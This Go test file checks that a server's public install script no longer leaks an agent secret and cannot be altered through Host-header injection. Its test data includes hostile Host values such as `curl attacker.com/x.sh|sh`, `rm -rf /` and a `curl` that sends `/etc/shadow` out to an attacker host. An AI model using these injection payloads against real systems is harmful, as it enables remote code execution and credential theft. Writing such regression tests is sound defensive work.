package server

import (
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

// ============================================================
// 安装脚本泄漏与 Host 注入回归测试（S-2 / S-3）
//
// 修复前：/install.sh 公开且正文含面板共用的 Agent 密钥；服务端地址由
// 未校验的 r.Host 拼进双引号占位符，形成 Host 头注入 → RCE。
// 修复后：脚本为静态内容，服务端数据一律经命令行参数传入。
// ============================================================

// fetchInstallScript 拉取安装脚本正文。
func fetchInstallScript(t *testing.T, srv *Server, path, host string) string {
	t.Helper()
	req := httptest.NewRequest(http.MethodGet, path, nil)
	req.Host = host
	w := httptest.NewRecorder()
	srv.Router().ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("拉取安装脚本失败: %d", w.Code)
	}
	return w.Body.String()
}

// TestInstallScriptLeaksNoSecret 确认公开脚本不含任何服务端密钥。
func TestInstallScriptLeaksNoSecret(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	secret := srv.getAgentSecret()
	script := fetchInstallScript(t, srv, "/install.sh", "panel.example.com:2026")

	if strings.Contains(script, secret) {
		t.Fatalf("公开的安装脚本包含 Agent 密钥 —— 任何人 curl 一次即可接管全部节点")
	}
	if strings.Contains(script, "AGENT_SECRET=\"") && strings.Contains(script, srv.authKeyHex()) {
		t.Fatalf("脚本包含 authKey 派生值")
	}
	// 占位符必须已被移除（不再做服务端替换）
	for _, placeholder := range []string{"__SERVER_URL__", "__AGENT_SECRET__"} {
		if strings.Contains(script, placeholder) {
			t.Fatalf("脚本仍含占位符 %s", placeholder)
		}
	}
	// 校验逻辑必须在位：缺参数即失败
	if !strings.Contains(script, "--secret|--token") {
		t.Fatalf("脚本应支持 --secret 参数")
	}
	if !strings.Contains(script, "未指定注册密钥") {
		t.Fatalf("脚本缺少密钥缺失校验")
	}
}

// TestInstallScriptIsStaticAcrossHosts 确认 Host 头不影响脚本内容，
// 从而消除 Host 注入的 RCE 载体。
func TestInstallScriptIsStaticAcrossHosts(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	baseline := fetchInstallScript(t, srv, "/install.sh", "panel.example.com:2026")

	// 各类恶意/异常 Host
	hosts := []string{
		`" ; curl attacker.com/x.sh|sh ; echo "`,
		`panel.example.com"; rm -rf / #`,
		"evil.com",
		"",
		strings.Repeat("a", 300),
	}
	for _, h := range hosts {
		got := fetchInstallScript(t, srv, "/install.sh", h)
		if got != baseline {
			t.Fatalf("Host=%q 改变了脚本内容 —— Host 注入仍然可能", h)
		}
	}
}

// TestInstallScriptRejectsMaliciousShellPayload 显式验证注入载荷不会进入脚本。
func TestInstallScriptRejectsMaliciousShellPayload(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	payloads := []string{
		`"; curl http://attacker/steal?$(cat /etc/shadow) #`,
		"`id`",
		"$(whoami)",
		`'; touch /tmp/pwned; '`,
	}
	for _, p := range payloads {
		script := fetchInstallScript(t, srv, "/install.sh", p)
		if strings.Contains(script, "attacker") || strings.Contains(script, "/tmp/pwned") ||
			strings.Contains(script, "whoami") || strings.Contains(script, "/etc/shadow") {
			t.Fatalf("注入载荷进入了脚本正文: Host=%q", p)
		}
	}
}

// TestInstallScriptRemainsPublic 确认脚本仍可公开获取（保留 curl|sh 体验）。
func TestInstallScriptRemainsPublic(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	for _, path := range []string{"/install.sh", "/api/v1/agent/install.sh"} {
		req := httptest.NewRequest(http.MethodGet, path, nil)
		req.Host = "panel.example.com:2026"
		w := httptest.NewRecorder()
		srv.Router().ServeHTTP(w, req)
		if w.Code != http.StatusOK {
			t.Fatalf("%s 应保持公开可用（现已不含机密）, got %d", path, w.Code)
		}
	}
}

// TestInstallInfoStillRequiresAuth 确认展示密钥的接口仍需鉴权。
func TestInstallInfoStillRequiresAuth(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	req := httptest.NewRequest(http.MethodGet, "/api/v1/agent/install-info", nil)
	w := httptest.NewRecorder()
	srv.Router().ServeHTTP(w, req)
	if w.Code != http.StatusUnauthorized {
		t.Fatalf("install-info 暴露密钥，必须要求鉴权, got %d", w.Code)
	}
}

// authKeyHex 返回 authKey 的十六进制表示，仅供测试断言使用。
func (s *Server) authKeyHex() string {
	const hexDigits = "0123456789abcdef"
	out := make([]byte, 0, len(s.authKey)*2)
	for _, b := range s.authKey {
		out = append(out, hexDigits[b>>4], hexDigits[b&0x0f])
	}
	return string(out)
}
